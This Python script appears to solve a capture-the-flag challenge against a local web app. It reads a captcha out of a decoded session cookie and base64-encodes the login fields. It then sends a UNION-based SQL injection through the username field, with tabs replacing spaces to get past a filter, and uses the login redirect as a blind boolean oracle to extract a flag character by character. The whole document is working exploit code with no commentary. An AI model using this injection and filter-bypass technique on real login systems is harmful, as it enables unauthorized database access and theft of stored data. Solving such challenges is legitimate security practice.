import base64, json, re, string, sys, time
import requests

BASE = 'http://127.0.0.1:8193'
s = requests.Session()

def b64(s_):
    return base64.b64encode(s_.encode()).decode()

def captcha():
    r = s.get(BASE + '/login')
    c = s.cookies.get('session')
    payload = c.split('.')[0]
    payload += '=' * (-len(payload) % 4)
    return json.loads(base64.urlsafe_b64decode(payload))['captcha']

def attempt(username, password):
    cap = captcha()
    r = s.post(BASE + '/login', data={
        'username': b64(username),
        'password': b64(password),
        'captcha': cap,
    }, allow_redirects=False)
    return r.headers.get('Location', '')

print('[+] baseline guest:', attempt('guest', 'guest'))
print('[+] baseline bad  :', attempt('guest', 'nope'))

def oracle(cond):
    # tab is SQL whitespace and survives d()'s replace(' ', '')
    payload = "'\tUNION\tSELECT\t'admin'\tFROM\tfl4gz_1s_h3re\tWHERE\t" + cond + "\t--\t"
    loc = attempt(payload, 'x')
    return loc.endswith('/account')

# confirm the table/column works with a tautology
print('[+] tautology:', oracle("1=1"))
print('[+] contradiction:', oracle("1=0"))

def extract(expr):
    out = ''
    for pos in range(1, 200):
        found = None
        for ch in string.printable:
            if ch in "'\\\t\r\n": continue
            if oracle(f"substr((SELECT\tfl4gz\tFROM\tfl4gz_1s_h3re),{pos},1)='{ch}'"):
                found = ch
                break
        if found is None:
            break
        out += found
        print(f'[{pos:02d}] {out}')
        if found == '}':
            break
    return out

flag = extract(None)
print('[+] FLAG:', flag)
